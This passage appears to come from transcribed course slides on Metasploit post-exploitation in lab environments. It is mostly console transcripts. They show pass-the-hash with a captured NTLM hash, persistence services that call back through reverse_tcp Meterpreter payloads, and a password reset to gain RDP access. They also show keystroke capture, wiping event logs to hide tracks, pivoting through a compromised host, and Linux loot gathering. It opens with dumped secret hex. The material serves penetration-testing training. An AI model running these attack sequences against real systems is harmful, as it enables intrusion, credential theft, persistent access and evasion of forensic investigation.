old/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66 d4 3b 95 80 92 7d 67 78 b7 1d f9 2d a5 55 b7 a3 61 aa 4d 86 95 85 43 86 e3 12 9e c4 91 cf 9a 5b d8 bb 0d ae fa d3 41 e0 d8 66 3d 19 75 a2 d1 b2
```

`[the DPAPI_SYSTEM and NL$KM hex is normalized for the 0/O, 1/l, 8/B and 6/G glyph ambiguity — byte count and structure are certain, individual nibbles are best-effort]`

## PAGE 34

**[1]**

### Pass-The-Hash

- Pass-the-hash is an exploitation technique that involves capturing or harvesting NTLM hashes or clear-text passwords and utilizing them to authenticate with the target legitimately.
- We can use the PsExec module to legitimately authenticate with the target system via SMB.
- This technique will allow us to obtain access to the target system via legitimate credentials as opposed to obtaining access via service exploitation.

**[2]**

```text
msf6 exploit(windows/smb/psexec) > set SMBUser Administrator
SMBUser => Administrator

msf6 exploit(windows/smb/psexec) > set SMBPass aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d
SMBPass => aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d

msf6 exploit(windows/smb/psexec) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] 10.2.29.165:445 - Connecting to the server...
[*] 10.2.29.165:445 - Authenticating to 10.2.29.165:445 as user 'Administrator'...
[*] 10.2.29.165:445 - Selecting PowerShell target
[*] 10.2.29.165:445 - Executing the payload...
[+] 10.2.29.165:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (200262 bytes) to 10.2.29.165
[*] Meterpreter session 2 opened (10.10.5.2:4444 -> 10.2.29.165:49990) at 2021-11-25 06:00:21 +0530
```

**[3]**

### Establishing Persistence On Windows

- Persistence consists of techniques that adversaries use to keep access to systems across restarts, changed credentials, and other interruptions that could cut off their access.
- Gaining an initial foothold is not enough, you need to setup and maintain persistent access to your targets.
- We can utilize various post exploitation persistence modules to ensure that we always have access to the target system.

## PAGE 35

**[1]**

`[capture is cropped on the left — the msf prompts are cut off]`

```text
setg RHOSTS 10.2.19.11
RHOSTS => 10.2.19.11

db_nmap -sV 10.2.19.11
[*] Nmap: Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-25 06:24 IST
[*] Nmap: Stats: 0:00:28 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 36.36% done; ETC: 06:25 (0:00:46 remaining)
[*] Nmap: Stats: 0:00:56 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 36.36% done; ETC: 06:27 (0:01:35 remaining)
[*] Nmap: Stats: 0:01:01 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 72.73% done; ETC: 06:26 (0:00:22 remaining)
[*] Nmap: Nmap scan report for 10.2.19.11
[*] Nmap: Host is up (0.0037s latency).
[*] Nmap: Not shown: 989 closed ports
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49156/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49163/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 67.99 seconds
```

**[2]**

```text
meterpreter >
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x64/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator

meterpreter >
Background session 1? [y/N]

msf6 exploit(windows/http/rejetto_hfs_exec) > search platform:windows persistence

Matching Modules
================

   #   Name                                                   Disclosure Date  Rank       Check  Description
   -   ----                                                   ---------------  ----       -----  -----------
   0   exploit/windows/local/persistence                        2011-10-19       excellent  No     Windows Persistent Registry Startup Payload Installer
   1   exploit/windows/local/persistence_image_exec_options     2008-06-28       excellent  No     Windows Silent Process Exit Persistence
   2   exploit/windows/local/persistence_service                2018-10-20       excellent  No     Windows Persistent Service Installer
   3   exploit/windows/local/ps_wmi_exec                        2012-08-19       excellent  No     Authenticated WMI Exec via Powershell
   4   exploit/windows/local/registry_persistence               2015-07-01       excellent  Yes    Windows Registry Only Persistence
   5   exploit/windows/local/s4u_persistence                    2013-01-02       excellent  No     Windows Manage User Level Persistent Payload Installer
   6   exploit/windows/local/vss_persistence                    2011-10-21       excellent  No     Persistent Payload in Windows Volume Shadow Copy
   7   exploit/windows/local/wmi_persistence                    2017-06-06       normal     No     WMI Event Subscription Persistence
   8   post/windows/gather/enum_ad_managedby_groups                               normal     No     Windows Gather Active Directory Managed Groups
   9   post/windows/manage/persistence_exe                                        normal     No     Windows Manage Persistent EXE Payload Installer
   10  post/windows/manage/sshkey_persistence                                     good       No     SSH Key Persistence

Interact with a module by name or index. For example info 10, use 10 or use post/windows/manage/sshkey_persistence
```

## PAGE 36

**[1]**

```text
msf6 exploit(windows/local/persistence_service) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > show options

Module options (exploit/windows/local/persistence_service):

   Name                 Current Setting  Required  Description
   ----                 ---------------  --------  -----------
   REMOTE_EXE_NAME                       no        The remote victim name. Random string as default.
   REMOTE_EXE_PATH                       no        The remote victim exe path to run. Use temp directory as default.
   RETRY_TIME           5                no        The retry time that shell connect failed. 5 seconds as default.
   SERVICE_DESCRIPTION                   no        The description of service. Random string as default.
   SERVICE_NAME                          no        The name of service. Random string as default.
   SESSION                               yes       The session to run this module on.

Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.5.2        yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Windows
```

**[2]**

```text
msf6 exploit(windows/local/persistence_service) > set SESSION 1
SESSION => 1
msf6 exploit(windows/local/persistence_service) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[-] Only support for windows meterpreter/shell reverse staged payload
[*] Exploit completed, but no session was created.

msf6 exploit(windows/local/persistence_service) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf6 exploit(windows/local/persistence_service) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Running module against WIN-OMCNBKR66MN
[+] Meterpreter service exe written to C:\Users\ADMINI~1\AppData\Local\Temp\1\jkXfvof.exe
[*] Creating service REoKeyV
[*] Sending stage (175174 bytes) to 10.2.19.11
[*] Cleanup Meterpreter RC File: /root/.msf4/logs/persistence/WIN-OMCNBKR66MN_20211125.3247/WIN-OMCNBKR66MN_20211125.3247.rc
[*] Meterpreter session 2 opened (10.10.5.2:4444 -> 10.2.19.11:49202) at 2021-11-25 06:32:48 +0530

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > exit
[*] Shutting down Meterpreter...

[*] 10.2.19.11 - Meterpreter session 2 closed. Reason: User exit
```

## PAGE 37

**[1]**

```text
msf6 exploit(multi/handler) > show options

Module options (exploit/multi/handler):

   Name  Current Setting  Required  Description
   ----  ---------------  --------  -----------

Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST                      yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Wildcard Target

msf6 exploit(multi/handler) > set LHOST eth1
LHOST => 10.10.5.2
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Sending stage (175174 bytes) to 10.2.19.11
[*] Meterpreter session 3 opened (10.10.5.2:4444 -> 10.2.19.11:49209) at 2021-11-25 06:34:01 +0530
```

**[2]**

### Enabling RDP

- The Remote Desktop Protocol (RDP) is a proprietary GUI remote access protocol developed by Microsoft and is used to remotely connect and interact with a Windows system.
- RDP uses TCP port 3389 by default.
- RDP is disabled by default, however, we can utilize an MSF exploit module to enable RDP on the Windows target and consequently utilize RDP to remotely access to the target system.
- RDP authentication requires a legitimate user account on the target system as well as the user's password in clear-text.

## PAGE 38

**[1]**

```text
+ -- --=[ 1972 exploits - 1088 auxiliary - 338 post ]
+ -- --=[ 562 payloads - 45 encoders - 10 nops ]
+ -- --=[ 7 evasion ]

msf5 > workspace -a RDP
[*] Added workspace: RDP
[*] Workspace: RDP

msf5 > setg RHOSTS 10.2.19.254
RHOSTS => 10.2.19.254

msf5 > db_nmap -sV 10.2.19.254
[*] Nmap: Starting Nmap 7.70 ( https://nmap.org ) at 2021-11-26 02:14 IST
[*] Nmap: Stats: 0:00:37 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 40.00% done; ETC: 02:16 (0:00:54 remaining)
[*] Nmap: Stats: 0:01:00 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 80.00% done; ETC: 02:15 (0:00:15 remaining)
[*] Nmap: Nmap scan report for 10.2.19.254
[*] Nmap: Host is up (0.0030s latency).
[*] Nmap: Not shown: 990 closed ports
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        BadBlue httpd 2.7
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49163/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49165/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 60.65 seconds
```

**[2]**

```text
msf5 exploit(windows/http/badblue_passthru) > set target BadBlue\ EE\ 2.7\ Universal
target => BadBlue EE 2.7 Universal
msf5 exploit(windows/http/badblue_passthru) > exploit

[*] Started reverse TCP handler on 10.10.5.3:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (180291 bytes) to 10.2.19.254
[*] Meterpreter session 1 opened (10.10.5.3:4444 -> 10.2.19.254:49185) at 2021-11-26 02:17:05 +0530

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 0
Meterpreter     : x86/windows

meterpreter >
Background session 1? [y/N]

msf5 exploit(windows/http/badblue_passthru) > search enable_rdp

Matching Modules
================

   #  Name                              Disclosure Date  Rank    Check  Description
   -  ----                              ---------------  ----    -----  -----------
   0  post/windows/manage/enable_rdp                     normal  No     Windows Manage Enable Remote Desktop

msf5 exploit(windows/http/badblue_passthru) > use post/windows/manage/enable_rdp
```

`[screenshot ends here — the next command is half-typed]`

## PAGE 39

**[1]**

```text
meterpreter > shell
Process 2992 created.
Channel 2 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>net users

User accounts for \\

-------------------------------------------------------------------------------
Administrator            Guest
The command completed with one or more errors.


C:\Windows\system32>net user administrator hacker_123321
The command completed successfully.
```

**[2]**

```text
root@attackdefense:~# xfreerdp /u:administrator /p:hacker_123321 /v:10.2.19.254
```

**[3]**

### Keylogging

- Keylogging is the process of recording or capturing the keystrokes entered on a target system.
- This technique is not limited to post exploitation, there are plenty of programs and USB devices that can be used to capture and transmit the keystrokes entered on a system.
- Meterpreter on a Windows system provides us with the ability to capture the keystrokes entered on a target system and download them back to our local system.

## PAGE 40

**[1]**

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator

meterpreter > pgrep explorer
2312

meterpreter > migrate 2312
[*] Migrating from 2780 to 2312...
[*] Migration completed successfully.
```

## PAGE 41

**[1]**

```text
meterpreter >
meterpreter > keyscan_start

Starting the keystroke sniffer ...
meterpreter > keyscan_dump

Dumping captured keystrokes...
<Shift>Username<Shift>:<Shift>Admin<CR>
<Shift>Password<Shift>:L<^H>hacked321

meterpreter > keyscan_dump
Dumping captured keystrokes...

<CR>
<CR>
<Shift>This is some sample data<CR>

meterpreter > keyscan_dump
Dumping captured keystrokes...

meterpreter > keyscan_stop
Stopping the keystroke sniffer...

meterpreter > keyscan_start
Starting the keystroke sniffer ...

meterpreter > keyscan_dump
Dumping captured keystrokes...
ipconfig<CR>
```

## PAGE 42

**[1]**

### Windows Event Logs

- The Windows OS stores and catalogs all actions/events performed on the system and stores them in the Windows Event log.
- Event logs are categorized based on the type of events they store:
  - **Application logs:** Stores application/program events like startups, crashes etc.
  - **System logs:** Stores system events like startups, reboots etc.
  - **Security logs:** Stores security events like password changes, authentication failures etc.
- Event logs can be accessed via the Event Viewer on Windows.
- The event logs are the first stop for any forensic investigator after a compromise has been detected. It is therefore very important to clear your tracks after you are done with your assessment.

**[2]**

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows

meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator

meterpreter > shell
Process 1528 created.
Channel 1 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Program Files (x86)\BadBlue\EE>net user administrator Password_123321
The command completed successfully.

C:\Program Files (x86)\BadBlue\EE>^C
Terminate channel 1? [y/N] y
```

## PAGE 43

**[1]**

```text
meterpreter > clearev
Wiping 255 records from Application...
Wiping 501 records from System...
Wiping 15901 records from Security...
```

**[2]**

### Pivoting

- Pivoting is a post exploitation technique that involves utilizing a compromised host to attack other systems on the compromised host's private internal network.
- After gaining access to one host, we can use the compromised host to exploit other hosts on the same internal network to which we could not access previously.
- Meterpreter provides us with the ability to add a network route to the internal network's subnet and consequently scan and exploit other systems on the network.

## PAGE 44

**[1]**

### Pivoting Visualized

```text
        Attacker                 Victim 1                 Victim 2
      192.168.1.2              192.168.1.3               10.10.10.3
                               10.10.10.2

   Network: 192.168.1.0/24          Network: 10.10.10.10/24
```

`[diagram — two overlapping network circles; red arrows run Attacker → Victim 1 → Victim 2]`

## PAGE 45

**[1]**

```text
+ -- --=[ 2160 exploits - 1146 auxiliary - 367 post ]
+ -- --=[ 596 payloads - 45 encoders - 10 nops ]
+ -- --=[ 8 evasion ]

Metasploit tip: To save all commands executed since start up
to a file, use the makerc command

msf6 > workspace -a pivoting
[*] Added workspace: pivoting
[*] Workspace: pivoting

msf6 > db_nmap -sV 10.2.27.1
[*] Nmap: Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-26 05:23 IST
[*] Nmap: Stats: 0:00:22 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 44.44% done; ETC: 05:24 (0:00:26 remaining)
[*] Nmap: Stats: 0:00:50 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 44.44% done; ETC: 05:25 (0:01:01 remaining)
[*] Nmap: Nmap scan report for 10.2.27.1
[*] Nmap: Host is up (0.0030s latency).
[*] Nmap: Not shown: 991 closed ports
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 66.93 seconds
```

**[2]**

```text
Interface 1

Name           : AWS PV Network Device #0
Hardware MAC   : 02:5c:9a:74:9a:fc
MTU            : 9001
IPv4 Address   : 10.2.27.1
IPv4 Netmask   : 255.255.240.0
IPv6 Address   : fe80::7cfb:edd2:1dca:2aaa
IPv6 Netmask   : ffff:ffff:ffff:ffff::

Interface 2

Name           : Microsoft ISATAP Adapter #2
Hardware MAC   : 00:00:00:00:00:00
MTU            : 1280
IPv6 Address   : fe80::5efe:a02:1b01
IPv6 Netmask   : ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff

meterpreter > run autoroute -s 10.2.27.0/20

[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]

[*] Adding a route to 10.2.27.0/255.255.240.0...
[+] Added route to 10.2.27.0/255.255.240.0 via 10.2.27.1

[*] Use the -p option to list all active routes
```

## PAGE 46

**[1]**

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > sessions -n victim-1 -i 1
[*] Session 1 named to victim-1
msf6 exploit(windows/http/rejetto_hfs_exec) > sessions

Active sessions
===============

  Id  Name      Type         Information                                              Connection
  --  ----      ----         -----------                                              ----------
  1   victim-1  meterpreter  x86/windows WIN-OMCNBKR66MN\Administrator @ WIN-OMCNBKR66MN  10.10.5.2:4444 -> 10.2.27.1:49196 (10.2.27.1)
```

**[2]**

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 10.2.27.187
RHOSTS => 10.2.27.187

msf6 auxiliary(scanner/portscan/tcp) > set PORTS 1-100
PORTS => 1-100

msf6 auxiliary(scanner/portscan/tcp) > exploit

[+] 10.2.27.187: - 10.2.27.187:80 - TCP OPEN
[*] 10.2.27.187: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

msf6 auxiliary(scanner/portscan/tcp) > sessions 1
[*] Starting interaction with victim-1...

meterpreter > portfwd add -l 1234 -p 80 -r 10.2.27.187
[*] Local TCP relay created: :1234 <-> 10.2.27.187:80
meterpreter >
Background session victim-1? [y/N]
msf6 auxiliary(scanner/portscan/tcp) > db_namp -sS -sV -p 1234 localhost
[-] Unknown command: db_namp
msf6 auxiliary(scanner/portscan/tcp) > db_nmap -sS -sV -p 1234 localhost
[*] Nmap: Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-26 05:32 IST
[*] Nmap: Nmap scan report for localhost (127.0.0.1)
[*] Nmap: Host is up (0.000046s latency).
[*] Nmap: Other addresses for localhost (not scanned): ::1
[*] Nmap: PORT     STATE SERVICE VERSION
[*] Nmap: 1234/tcp open  http    BadBlue httpd 2.7
[*] Nmap: Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 15.68 seconds
```

**[3]**

```text
msf6 exploit(windows/http/badblue_passthru) > set payload windows/meterpreter/bind_tcp
payload => windows/meterpreter/bind_tcp

msf6 exploit(windows/http/badblue_passthru) > show options

Module options (exploit/windows/http/badblue_passthru):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   Proxies                   no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS                    yes       The target host(s), range CIDR identifier, or hosts file with syntax 'file:<path>'
   RPORT    80               yes       The target port (TCP)
   SSL      false            no        Negotiate SSL/TLS for outgoing connections
   VHOST                     no        HTTP server virtual host

Payload options (windows/meterpreter/bind_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LPORT     4444             yes       The listen port
   RHOST                      no        The target address

Exploit target:

   Id  Name
   --  ----
   0   BadBlue EE 2.7 Universal
```

## PAGE 47

**[1]**

```text
msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.2.27.187
RHOSTS => 10.2.27.187

msf6 exploit(windows/http/badblue_passthru) > set LPORT 4433
LPORT => 4433

msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Trying target BadBlue EE 2.7 Universal...
[*] Started bind TCP handler against 10.2.27.187:4433
[*] Sending stage (175174 bytes) to 10.2.27.187
[*] Meterpreter session 2 opened (10.2.27.1:49326 -> 10.2.27.187:4433) at 2021-11-26 05:35:58 +0530

meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
```

**[2]**

### Linux Post Exploitation Modules

- The MSF provides us with various post exploitation modules for both Windows and Linux.
- We can utilize these post exploitation modules to enumerate information about the Linux system we currently have access to:
  - Enumerate system configuration
  - Enumerate environment variables
  - Enumerate network configuration
  - VM check
  - Enumerate user history

**[3]**

```text
msf5 > workspace -a Linux_PE
[*] Added workspace: Linux_PE
[*] Workspace: Linux_PE

msf5 > setg RHOSTS 192.112.165.3
RHOSTS => 192.112.165.3

msf5 > db_nmap -sV 192.112.165.3
[*] Nmap: Starting Nmap 7.70 ( https://nmap.org ) at 2021-11-26 22:58 UTC
[*] Nmap: Nmap scan report for target-1 (192.112.165.3)
[*] Nmap: Host is up (0.00011s latency).
[*] Nmap: Not shown: 998 closed ports
[*] Nmap: PORT    STATE SERVICE     VERSION
[*] Nmap: 139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
[*] Nmap: 445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
[*] Nmap: MAC Address: 02:42:C0:70:A5:03 (Unknown)
[*] Nmap: Service Info: Host: VICTIM-1
```

## PAGE 48

**[1]**

```text
msf5 exploit(linux/samba/is_known_pipename) > sessions

Active sessions
===============

  Id  Name  Type  Information                                        Connection
  --  ----  ----  -----------                                        ----------
  1         shell cmd/unix  192.112.165.2:42245 -> 192.112.165.3:445 (192.112.165.3)

msf5 exploit(linux/samba/is_known_pipename) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.112.165.2:4433
[*] Sending stage (985320 bytes) to 192.112.165.3
[*] Meterpreter session 2 opened (192.112.165.2:4433 -> 192.112.165.3:43166) at 2021-11-26 23:00:28 +0000
[*] Command stager progress: 100.00% (773/773 bytes)

msf5 exploit(linux/samba/is_known_pipename) > sessions

Active sessions
===============

  Id  Name  Type         Information                                     Connection
  --  ----  ----         -----------                                     ----------
  1         shell cmd/unix  192.112.165.2:42245 -> 192.112.165.3:445 (192.112.165.3)
  2         meterpreter x86/linux  uid=0, gid=0, euid=0, egid=0 @ 192.112.165.3  192.112.165.2:4433 -> 192.112.165.3:43166 (192.112.165.3)
```

**[2]**

```text
meterpreter > sysinfo
Computer     : 192.112.165.3
OS           : Debian 8.11 (Linux 5.4.0-88-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux

meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0

meterpreter > shell
Process 36 created.
Channel 1 created.
/bin/bash -i
bash: cannot set terminal process group (8): Inappropriate ioctl for device
bash: no job control in this shell
root@victim-1:/tmp# whoami
whoami
root
root@victim-1:/tmp#
```

## PAGE 49

**[1]**

```text
msf5 exploit(linux/samba/is_known_pipename) > searchenum_configs
^CInterrupt: use the 'exit' command to quit
msf5 exploit(linux/samba/is_known_pipename) > search enum_configs

Matching Modules
================

   #  Name                              Disclosure Date  Rank    Check  Description
   -  ----                              ---------------  ----    -----  -----------
   1  post/linux/gather/enum_configs                     normal  No     Linux Gather Configurations

msf5 exploit(linux/samba/is_known_pipename) > use post/linux/gather/enum_configs
msf5 post(linux/gather/enum_configs) > show options

Module options (post/linux/gather/enum_configs):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.
```

**[2]**

```text
msf5 post(linux/gather/enum_configs) > loot

Loot
====

host           service  type             name                  content     info  path
----           -------  ----             ----                  -------     ----  ----
192.112.165.3           linux.enum.conf  shells                text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt
192.112.165.3           linux.enum.conf  sepermit.conf         text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_680315.txt
192.112.165.3           linux.enum.conf  ca-certificates.conf  text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_489684.txt
192.112.165.3           linux.enum.conf  access.conf           text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_097387.txt
192.112.165.3           linux.enum.conf  rpc                   text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_484843.txt
192.112.165.3           linux.enum.conf  ldap.conf             text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_262951.txt
192.112.165.3           linux.enum.conf  sysctl.conf           text/plain        /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_000683.txt

msf5 post(linux/gather/enum_configs) > cat /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt
[*] exec: cat /root/.msf4/loot/20211126230647_Linux_PE_192.112.165.3_linux.enum.conf_788071.txt

# /etc/shells: valid login shells
/bin/sh
/bin/dash
/bin/bash
```

`[each path wraps onto a second line in the console; the two halves are joined here]`

**[3]**

```text
msf5 post(multi/gather/env) > use post/linux/gather/enum_network
msf5 post(linux/gather/enum_network) > show options
```

## PAGE 50

**[1]**

`[capture starts mid-output — the module header above "Basic options" is cut off]`

```text
Basic options:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

Description:
   This module checks whether popular system hardening mechanisms are
   in place, such as SMEP, SMAP, SELinux, PaX and grsecurity. It also
   tries to find installed applications that can be used to hinder,
   prevent, or detect attacks, such as tripwire, snort, and apparmor.
   This module is meant to identify Linux Secure Modules (LSM) in
   addition to various antivirus, IDS/IPS, firewalls, sandboxes and
   other security related software.

msf5 post(linux/gather/enum_protections) > set SESSION 3
SESSION => 3
msf5 post(linux/gather/enum_protections) > run

[*] Running module against 192.112.165.3 [victim-1]

[*] Info:
[+] Debian GNU/Linux 8
[+] Linux victim-1 5.4.0-88-generic #99-Ubuntu SMP Thu Sep 23 17:29:00 UTC 2021 x86_64 GNU/Linux
[*] Finding system protections...
[+] ASLR is enabled
[+] SMEP is enabled
[+] SMAP is enabled
[+] Yama is installed and enabled
[*] Finding installed applications...
[+] iptables found: /sbin/iptables
[+] tcpdump found: /usr/sbin/tcpdump
[+] wireshark found: /usr/bin/wireshark
```

**[2]**

```text
msf5 post(linux/gather/enum_system) > set SESSION 3
SESSION => 3
msf5 post(linux/gather/enum_system) > run

[+] Info:
[+] Debian GNU/Linux 8
[+] Linux victim-1 5.4.0-88-generic #99-Ubuntu SMP Thu Sep 23 17:29:00 UTC 2021 x86_64 GNU/Linux
[+] Module running as "root" user

[*] Linux version stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_558752.txt
[*] User accounts stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_000066.txt
[*] Installed Packages stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_461525.txt
[*] Running Services stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_298160.txt
[*] Cron jobs stored in /root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_linux.enum.syste_837336.txt
